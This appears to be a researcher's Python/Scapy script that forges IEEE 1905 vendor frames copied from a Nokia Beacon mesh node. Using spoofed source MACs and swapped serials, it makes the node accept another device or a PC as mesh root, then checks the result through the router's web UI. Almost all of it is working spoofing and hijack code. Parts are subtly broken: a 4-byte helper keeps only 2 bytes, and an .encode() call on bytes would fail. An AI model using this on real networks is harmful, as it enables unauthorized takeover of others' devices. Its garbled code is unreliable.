"""Round 3: forge 193's OWN native BSGS root-claim structure (from captured 193 frames),
with serial repointed to 195 / PC. Native prefix 0b001a + 14B blob copied verbatim from 193's
own frame; variants swap the 12-byte serial and the MAC-TLV. Isolated segment (193 unplugged)."""
import os, sys, struct, time, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]; tf = iobj.name
def h2b(m): return bytes.fromhex(m.replace(":", ""))
MCAST = "MAC_03"
M193 = "MAC_17"; M195 = "MAC_24"
S195 = "ALCLB2A55934".encode(); SFAKE = "ALCLPC000001".encode()
PCM = getattr(iobj, "mac", "MAC_29")

# 193's native vendor payload (verbatim from its own 193441 capture):
#   0b 00 1a | e0 30 05 01 00 14 f7 4d c4 72 01 01 0c | <12B serial> | 01 01 00 06 <4B MAC>
PFX  = bytes.fromhex("0b001ae03005010014f74dc47201010c")
TLVH = bytes.fromhex("01010006")
def h2b4(m): return bytes.fromhex(m.replace(":", "")[:4])
MAC193T = h2b4("b2:8f:a9:fa")
MAC195T = h2b4("e0:1f:2b:d1")  # hmm - TLV holds 4B prefix; 195's b28? no: use its own 4B prefix e0:1f:2b
MAC195T = h2b4("e0:1f:2b:d1")
MACPCT  = h2b4("e4:54:e8:6a")

def m1(mtype, mid, fid, flags=0x80):
    return struct.pack(">BH H B B", 0, mtype, mid & 0xFFFF, fid, flags)

def native_root(serial, tlv_mac, mid):
    return m1(0x0004, mid, 0) + PFX + serial + TLVH + tlv_mac

payloads = [
    ("195-root",     h2b(M195), native_root(S195,   MAC195T, 0xA000)),
    ("fake-root",    h2b(M195), native_root(SFAKE,  MAC195T, 0xA004)),
    ("pc-root",      h2b(PCM),  native_root(SFAKE,  MACPCT, 0xA008)),
]
print("iface", tf, "| PC", PCM)
print("== Round3: native-structure claims, 45s ==")
t_end = time.time() + 45; n = 0
i = 0
while time.time() < t_end:
    name, src, p = payloads[i % 3]
    sendp(Ether(src=src, dst=MCAST) / Raw(p), iface=tf, verbose=False); n += 1
    sendp(Ether(src=src, dst=M193) / Raw(p), iface=tf, verbose=False); n += 1
    i += 1
    time.sleep(0.2)
print("sent:", n)

ts = datetime.datetime.now().strftime("%H%M%S")
outf = os.path.join(os.getcwd(), "out", "pc193_r3_%s.pcap" % ts)
print("\n== 40s reaction capture ==")
pk = sniff(iface=tf, timeout=40, count=2000)
wrpcap(outf, pk)
MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LMQ",6:"LMR",7:"APCFG_SRCH",8:"APCFG_RESP"}
c_flip = c_apply = 0
newvendor = 0
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a": continue
    src = p[Ether].src.lower(); dst = p[Ether].dst.lower()
    body = r[14:]; mt = struct.unpack(">H", body[1:3])[0]
    if src == M193 and (S195 in r or SFAKE in r or h2b(PCM) in r): c_flip += 1
    if src == M193 and mt == 8: c_apply += 1
    # any NEW vendor payload structure from 193 (challenge/submit) != our native PFX
    if src == M193 and mt == 4 and PFX not in body and S195.encode() not in r:
        newvendor += 1
        print("  193 NEW VENDOR (possible challenge):", " ".join("%02x"%x for x in body[:48]))
        if newvendor > 6: break
print("193 frames carrying our serial/PC-MAC (repoint):", c_flip)
print("193 APCFG_RESPONSE:", c_apply)
print("193 new-structure vendor frames:", newvendor)

print("\n== 193 UI @18.1 (flip check) ==")
from nokia_beacon2 import Beacon2
PASS = os.environ.get("NOKIA_PASS", "__NOKIA_UI_PASS__")
try:
    nn = Beacon2("192.168.18.1", "admin", PASS)
    if nn.login():
        print("workMode:", nn.get("whw_beacon_mode_app_status_web_app.cgi?getWorkMode").get("workMode"))
        ms = nn.get("mesh_status_web_app.cgi")
        print("root_info:", ms.get("root_info"))
        print("is_rgwSerialNo:", ms.get("is_rgwSerialNo"))
    else:
        print("login FAILED")
except Exception as ex:
    print("unreachable:", str(ex)[:60])
print("DONE")


